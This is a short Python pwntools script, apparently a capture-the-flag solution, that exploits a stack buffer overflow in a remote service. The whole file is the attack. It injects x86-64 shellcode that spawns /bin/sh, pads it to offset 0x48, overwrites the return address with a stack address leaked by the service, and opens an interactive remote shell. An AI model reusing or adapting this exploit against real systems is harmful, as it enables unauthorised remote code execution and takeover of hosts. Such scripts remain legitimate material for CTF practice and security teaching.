import pwn
# import struct

# identify offset
offset = 0x48

# generate shellcode
shellcode = (
    b"\x48\x31\xd2\x52\x48\x89\xd6\x48\xb8\x2f\x62\x69\x6e\x2f\x73\x68\x00\x50"
    b"\x48\x89\xe7\x6a\x3b\x58\x0f\x05"
)

# create padding
padding = b"A" * (offset - len(shellcode))

# connect to remote server
io = pwn.remote(IP, PORT)

# leak memory address
io.recvuntil(b"The keyway sits at: ")
mem_addr = int(io.recvline().decode(), 16)

# construct payload
# struct.pack("<Q", mem_addr) the same as pwn.p64(mem_addr)
# payload = shellcode + padding + struct.pack("<Q", mem_addr)
payload = shellcode + padding + pwn.p64(mem_addr)

# send payload
io.recvuntil(b"Forge your latch-key: ")
io.sendline(payload)

# make shell interactive
io.interactive()
